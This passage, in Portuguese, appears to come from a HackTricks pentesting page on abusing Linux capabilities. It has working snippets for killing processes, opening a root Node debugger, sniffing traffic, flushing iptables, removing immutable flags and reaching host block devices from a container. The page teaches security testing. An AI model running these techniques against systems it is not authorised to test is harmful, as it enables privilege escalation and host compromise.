Suponhamos que o binário **`python`** tenha essa capacidade. Se você também pudesse **modificar alguma configuração de serviço ou de soquete** (ou qualquer arquivo de configuração relacionado a um serviço), poderia instalar uma backdoor nele, e então encerrar o processo relacionado a esse serviço e aguardar que o novo arquivo de configuração seja executado com sua backdoor.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**Elevação de privilégios com kill**

Se você tiver a capacidade kill e houver um **programa Node em execução como root** (ou como outro usuário), provavelmente poderá **enviar** a ele o **sinal SIGUSR1** e fazer com que **abra o depurador do Node** , ao qual você poderá se conectar.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**Esta capacidade permite vincular-se a portas da Internet abaixo de 1024.** Ela não concede diretamente privilégios mais amplos para elevação de privilégios.<sup>[[14]](#references)</sup>

**Exemplo com binário**

Se **`python`** tiver essa capacidade, poderá escutar em qualquer porta e até mesmo conectar-se, a partir dela, a qualquer outra porta (alguns serviços exigem conexões provenientes de portas com privilégios específicos).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permite que processos **criem soquetes RAW e PACKET**, possibilitando gerar e enviar pacotes de rede arbitrários. Isso pode gerar riscos de segurança em ambientes conteinerizados, como falsificação de pacotes, injeção de tráfego e contorno dos controles de acesso à rede. Agentes maliciosos podem explorar isso para interferir no roteamento do contêiner ou comprometer a segurança da rede do host, especialmente na ausência de proteções adequadas de firewall. Além disso, **CAP_NET_RAW** permite operações como ping por meio de solicitações ICMP RAW.<sup>[[14]](#references)</sup>

**Isso pode permitir a captura de pacotes por meio de uma interface de soquete adequada.** Não concede diretamente privilégios mais amplos para elevação de privilégios.<sup>[[14]](#references)</sup>

Para que haja exposição de credenciais, confirme também que a conta atual pode executar uma ferramenta de captura com capacidades efetivas, que o tráfego relevante passe por uma interface visível no namespace de rede da conta e que os dados de autenticação sejam enviados em texto sem criptografia. Por exemplo, credenciais de autenticação básica HTTP em HTTP não criptografado podem ser observadas na interface de loopback se a ferramenta de captura tiver acesso a ela. A transição para outra conta também exige que a credencial capturada funcione para outra identidade; uma capacidade de arquivo ou uma solicitação de login visível, por si só, não comprova a reutilização da senha.

Em um host sem fio, uma ferramenta executável de auditoria WPS, como `reaver` com `CAP_NET_RAW` efetivo, além de um AP e uma interface em modo monitor visíveis por meio de `iw dev`, é outra pista para análise. Isso **não** comprova que seja possível obter uma escalada de privilégios: o AP precisa oferecer autenticação por PIN do WPS sem bloqueio efetivo, estar acessível pela interface sem fio e revelar uma PSK; os privilégios do host só mudam se essa PSK for reutilizada em uma conta. A enumeração passiva deve informar os modos e as capacidades da interface, sem transmitir sondagens nem tentar PINs. Consulte [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755) para saber mais sobre a vulnerabilidade do PIN do WPS e a [documentação do projeto Reaver](https://github.com/shift/reaver-wps) para conhecer o comportamento da ferramenta.

**Exemplo com binário**

Se o binário **`tcpdump`** tiver essa capacidade, você poderá usá-lo para capturar informações de rede.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

Se o **ambiente** conceder essa capacidade, **`tcpdump`** também poderá usá-la para farejar o tráfego.<sup>[[14]](#references)</sup>

**Exemplo com binário 2**

O exemplo a seguir é um código **`python2`** que pode ser útil para interceptar o tráfego da interface "**lo**" (**localhost**). O código é do laboratório "_O básico: CAP-NET_BIND + NET_RAW_", de [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com).<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) concede ao titular o poder de **alterar configurações de rede**, incluindo configurações de firewall, tabelas de roteamento, permissões de soquete e configurações de interfaces de rede no namespace de rede atual. Também pode permitir o modo promíscuo em uma interface desse namespace; isso pode expor o tráfego entregue a essa interface, mas não permite, por si só, farejar interfaces arbitrárias em outros namespaces de rede.<sup>[[14]](#references)</sup>

Essas operações afetam o **namespace de rede atual** do processo. O controle do estado da rede do host requer `--network=host`, `hostNetwork: true` no Kubernetes ou uma primitiva separada para entrar em um namespace. `CAP_NET_RAW`, por si só, não oferece um shell genérico no host, mas já fez parte de uma exploração documentada e específica de protocolo: uma cadeia histórica no GCE combinou root, o namespace de rede do host, `CAP_NET_ADMIN`, `CAP_NET_RAW`, tráfego de metadados em texto não criptografado e uma solicitação suscetível a uma condição de corrida ao agente convidado para injetar uma chave SSH. Consulte [GCP - Escape de rede do Docker](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) para ver os pré-requisitos completos e as ressalvas sobre os metadados modernos via HTTPS.

**Exemplo com binário**

Suponhamos que o **binário python** tenha estas capacidades.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**Essa capacidade permite modificar flags de inode, como as de imutabilidade e somente acréscimo.** Ela não concede diretamente privilégios mais amplos.<sup>[[14]](#references)</sup>

**Exemplo com binário**

Se você descobrir que um arquivo é imutável e que o Python tem essa capacidade, poderá **remover o atributo de imutabilidade e tornar o arquivo modificável:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

As operações `FS_IOC_GETFLAGS` e `FS_IOC_SETFLAGS` leem e atualizam flags de inode; `FS_IMMUTABLE_FL` é a flag de imutabilidade removida neste exemplo.<sup>[[27]](#references)</sup>

> [!TIP]
> Observe que, normalmente, esse atributo de imutabilidade é definido e removido usando:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permite a execução da chamada de sistema `chroot(2)`, que pode permitir escapar de uma jaula `chroot(2)` mal construída por meio de técnicas conhecidas.<sup>[[11]](#references)[[14]](#references)</sup>

Esta é uma **capacidade de escapar de uma jaula chroot, não uma forma autônoma de escapar de um contêiner para o host**. Ela não expõe o sistema de arquivos do host nem contorna suas permissões. Se a raiz do host já estiver montada ou acessível por meio de `/proc/<pid>/root`, `chroot()` apenas define essa árvore existente como a raiz de caminhos do processo. Separadamente, alterar namespaces de montagem com `setns(2)` requer `CAP_SYS_CHROOT` e `CAP_SYS_ADMIN` no namespace de usuário do processo que faz a chamada, além de `CAP_SYS_ADMIN` no namespace de usuário que possui o namespace de montagem de destino.<sup>[[14]](#references)</sup>

- [Como escapar de várias soluções de chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t: ferramenta para escapar do chroot](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permite executar a chamada de sistema `reboot(2)` para reiniciar o sistema, incluindo comandos como `LINUX_REBOOT_CMD_RESTART2`; ela também habilita `kexec_load(2)` e, a partir do Linux 3.17, `kexec_file_load(2)`, para carregar, respectivamente, novos kernels ou kernels de falha assinados.<sup>[[14]](#references)</sup>

Dentro de um namespace PID privado, uma solicitação `reboot()` compatível encerra o processo init desse namespace, em vez de reiniciar o host. Portanto, o impacto de reiniciar o host exige o namespace PID inicial, normalmente por meio do compartilhamento de PID do host. Uma tomada de controle baseada em kexec também exige uma imagem compatível, uma chamada de sistema disponível e políticas permissivas de bloqueio e assinatura. Não acione nenhuma dessas operações em um host compartilhado apenas para validar a capacidade:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html) foi separada da mais abrangente **CAP_SYS_ADMIN** no Linux 2.6.37, concedendo especificamente a capacidade de usar a chamada `syslog(2)`. Essa capacidade permite visualizar endereços do kernel por meio de `/proc` e interfaces semelhantes quando a configuração `kptr_restrict` está definida como 1, controlando a exposição de endereços do kernel. Desde o Linux 2.6.39, o valor padrão de `kptr_restrict` é 0, o que significa que os endereços do kernel ficam expostos, embora muitas distribuições definam esse valor como 1 (ocultar os endereços, exceto para uid 0) ou 2 (sempre ocultar os endereços) por motivos de segurança.<sup>[[14]](#references)</sup>

Além disso, **CAP_SYSLOG** permite acessar a saída de `dmesg` quando `dmesg_restrict` está definido como 1. Apesar dessas mudanças, **CAP_SYS_ADMIN** mantém a capacidade de realizar operações `syslog` devido a precedentes históricos.<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html) amplia a funcionalidade da chamada de sistema `mknod` para além da criação de arquivos regulares, FIFOs (pipes nomeados) ou sockets de domínio UNIX. Ela permite especificamente criar arquivos especiais, que incluem:<sup>[[14]](#references)</sup>

- **S_IFCHR**: arquivos especiais de caractere, que são dispositivos como terminais.
- **S_IFBLK**: arquivos especiais de bloco, que são dispositivos como discos.

Essa capacidade é útil para processos que precisam criar arquivos de dispositivo, incluindo dispositivos de caractere ou de bloco.<sup>[[14]](#references)</sup>

Ela está incluída no conjunto de capacidades padrão documentado do Docker; verifique a configuração real do ambiente de execução em vez de presumir que todas as implantações usam os mesmos padrões ([lista padrão de capacidades do Moby](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

Para escapar de um contêiner, `CAP_MKNOD` pode criar um identificador ausente para um dispositivo real do host, mas **não** cria o dispositivo subjacente e **não** contorna o cgroup de dispositivos. A cadeia completa exige:

1. `CAP_MKNOD` efetiva no namespace de usuário inicial, pois a criação de dispositivos não é isolada por namespace.
2. O tipo correto de bloco ou caractere e os números major/minor de um dispositivo real do host.
3. Permissão do cgroup de dispositivos para abrir esse dispositivo.
4. Um leitor compatível com o sistema de arquivos ou `CAP_SYS_ADMIN` para montar um sistema de arquivos de bloco.
5. Permissões do sistema de arquivos e do LSM para criar e usar o nó.

Para um dispositivo de bloco de laboratório da família ext cujos números major/minor reais são `252:1`, uma validação somente para leitura é:

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Substitua os números pelos informados por `/sys/class/block/<device>/dev`. Se a criação do nó for bem-sucedida, mas abri-lo retornar `Operation not permitted`, o cgroup de dispositivos ainda está bloqueando o acesso. Esse é o resultado normal em um contêiner que tem apenas o `CAP_MKNOD` padrão do Docker, sem uma permissão explícita para o dispositivo.

Há também uma técnica distinta de **elevação local de privilégios com dois pontos de apoio** que não deve ser confundida com o acesso direto ao dispositivo do contêiner. Um processo root em um contêiner que compartilha o namespace de usuário inicial pode criar um nó de dispositivo de bloco, enquanto um shell sem privilégios no host, com UID correspondente, abre esse nó por meio de `/proc/<container-pid>/root`. A abertura é então avaliada no cgroup do shell do host, de modo que a negação do cgroup de dispositivos do contêiner deixa de proteger o dispositivo.<sup>[[7]](#references)</sup>

Dentro do contêiner, crie o nó e mantenha um processo em execução com o UID do ponto de apoio existente no host:

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

No shell existente do host com esse UID, identifique o PID do processo adormecido do contêiner no host e use a raiz do procfs desse processo como caminho para o dispositivo:

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

Essa cadeia exige os dois pontos de apoio, um namespace de usuário com mapeamento de identidade ou compartilhado, permissão para percorrer o `/proc/<pid>/root` de destino, um dispositivo real com números major/minor corretos e um cgroup externo que permita a abertura. `hidepid`, regras de acesso ptrace, um LSM, incompatibilidade do sistema de arquivos ou remapeamento do namespace de usuário podem interrompê-la. A técnica histórica é valiosa justamente por explicar como `/proc/<pid>/root` pode contornar a restrição do cgroup de dispositivos do *contêiner* ; ela não afirma que `CAP_MKNOD`, por si só, escape de um contêiner normalmente isolado.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

Nos kernels Linux atuais com recursos de arquivo, **`CAP_SETPCAP`** permite que uma thread adicione ao conjunto herdável recursos do conjunto de limites, remova recursos do conjunto de limites e altere seus securebits. Isso não permite que um processo conceda recursos arbitrariamente a outro processo; esse comportamento se aplica somente aos kernels anteriores à versão 2.6.25, sem suporte a recursos de arquivo.<sup>[[14]](#references)</sup>

A chamada de sistema `capset()` pode ajustar os próprios conjuntos efetivo, permitido e herdável de uma thread, mas o novo conjunto permitido não pode conter recursos que não estejam no conjunto permitido existente, e as atualizações do conjunto herdável continuam sujeitas às restrições do kernel.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [AttackDefense (Pentester Academy) - Laboratórios de elevação de privilégios com recursos do Linux](https://attackdefense.pentesteracademy.com)
- [2] [Grimório do Hacker - Elevação de privilégios no Linux](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Noções básicas de contêineres Linux: recursos](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Recursos do Linux: introdução](https://linux-audit.com/linux-capabilities-101/)
- [5] [Como tirar proveito dos recursos do Linux](https://www.linuxjournal.com/article/5737)
- [6] [Capacidades excessivas](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [Abuso do acesso a namespaces de montagem por meio de /proc/pid/root](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Capacidades do Linux: por que existem e como funcionam](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Entendendo as capacidades no Linux](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [Prova de conceito para contornar o seccomp se ptrace estiver permitido](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [Como escapar de várias soluções chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - exploit original de escape do Docker com CAP_DAC_READ_SEARCH, por Sebastian Krahmer](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - página do manual do Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - página do manual do Linux](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - página do manual do Linux](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - página de manual do Ubuntu](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - página do manual do Linux](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [Executando contêineres - Documentação do Docker](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - página do manual do Linux](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - página do manual do Linux](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - página do manual do Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [contido por ami](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - página do manual do Linux](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - página do manual do Linux](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - página do manual do Linux](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
